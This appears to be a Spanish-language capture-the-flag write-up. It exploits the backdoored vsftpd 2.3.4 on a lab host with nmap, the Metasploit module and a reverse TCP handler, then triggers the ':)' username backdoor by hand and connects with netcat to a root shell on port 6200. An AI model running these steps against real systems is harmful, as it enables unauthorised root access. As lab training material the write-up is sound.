**IP objetivo:** `172.17.0.2`

## 1. Reconocimiento (Nmap)

Realizamos un escaneo de puertos para identificar servicios abiertos y sus versiones:

**Comando:**

```bash
sudo nmap -T5 -sS -p- -sV 172.17.0.2
```

**Salida:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-25 16:46 -0600
Nmap scan report for 172.17.0.2
Host is up (0.0000020s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
MAC Address: 5A:27:5C:06:4B:3D (Unknown)
Service Info: OS: Unix

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.05 seconds
```

Tenemos 2 puertos abiertos:

- **80/tcp** — Apache httpd 2.4.58. Al visitar la página solo se encuentra la página por defecto de Apache, y al inspeccionar el código fuente tampoco hay nada relevante.
- **21/tcp** — `vsftpd 2.3.4`, una versión con una vulnerabilidad conocida (backdoor). Este será nuestro vector de ataque.

## 2. Explotación (Metasploit)

Abrimos la consola de Metasploit:

**Comando:**

```bash
msfconsole
```

Buscamos módulos relacionados con la versión detectada:

**Comando y salida:**

```
msf > search vsftpd 2.3.4

Matching Modules
================

   #  Full Name                             Disclosure Date  Rank       Check  Name
   -  ---------                             ---------------  ----       -----  ----
   0  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  Yes    VSFTPD 2.3.4 Backdoor Command Execution

Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/ftp/vsftpd_234_backdoor

msf > use 0
```

Configuramos el módulo con la IP objetivo (`RHOST`) y nuestra propia IP (`LHOST`) y lo ejecutamos:

**Comando y salida:**

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOST 172.17.0.2
RHOST => 172.17.0.2
msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.100.124
LHOST => 192.168.100.124
msf exploit(unix/ftp/vsftpd_234_backdoor) > run

[*] Started reverse TCP handler on 192.168.100.124:4444 
[*] 172.17.0.2:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 172.17.0.2:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 172.17.0.2:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 172.17.0.2:21 - Backdoor has been spawned!
[*] Exploit completed, but no session was created.
```

## 3. Activando el backdoor manualmente

Esta versión de `vsftpd` contiene una puerta trasera (backdoor) insertada intencionalmente por un tercero en el código fuente distribuido en su momento. Para activarla, basta con introducir una carita sonriente (`:)`) como parte del nombre de usuario al conectarse por FTP:

**Comando y salida:**

```
ftp 172.17.0.2
Connected to 172.17.0.2.
220 (vsFTPd 2.3.4)
Name (172.17.0.2:eyeslight): test:)
331 Please specify the password.
Password: <solo Enter>
```

El truco funciona porque el propio binario de `vsftpd` detecta la secuencia `:)` en el nombre de usuario y, como reacción, abre un listener en el puerto **6200** que entrega una shell de root sin autenticación.

## 4. Obteniendo la shell

Con el backdoor activado, nos conectamos al puerto 6200 con `netcat`:

**Comando y salida:**

```
nc 172.17.0.2 6200
whoami
root
```

Confirmamos acceso como `root` y localizamos la flag aunque no la necesitamos:

**Comando y salida:**

```
cd /root
ls -la
total 12
drwx------ 1 root root   16 Feb  3  2025 .
drwxr-xr-x 1 root root   18 Sep 25 22:45 ..
-rw-r--r-- 1 root root 3106 Apr 22  2024 .bashrc
drwxr-xr-x 1 root root   10 Feb  2  2025 .local
-rw-r--r-- 1 root root  161 Apr 22  2024 .profile
-rw-r--r-- 1 root root   33 Feb  3  2025 root.txt

cat root.txt
261fd3f32200f950f231816b4e9a0594
```

## 5. Explicación técnica de la vulnerabilidad

El código fuente de `vsftpd-2.3.4.tar.gz` fue comprometido entre el 30 de junio y el 3 de julio de 2011 en el servidor oficial de descargas. Alguien insertó una condición maliciosa en la función que procesa el comando de login: si el nombre de usuario enviado contenía la cadena `:)`, el servidor abría un shell de comandos (`/bin/sh`) enlazado al puerto TCP **6200**, accesible sin ninguna autenticación adicional.

Esto lo convierte en una vulnerabilidad de **ejecución remota de comandos (RCE)** trivial de explotar: no requiere credenciales válidas, no depende de un desbordamiento de buffer ni de manipulación de memoria, sino simplemente de una puerta trasera deliberada en el código. Una vez detectado el compromiso, el archivo fue retirado y reemplazado, pero la versión con el backdoor sigue siendo ampliamente usada en máquinas de laboratorio (como Metasploitable) para practicar este tipo de explotación.

---

**Flag:** `261fd3f32200f950f231816b4e9a0594`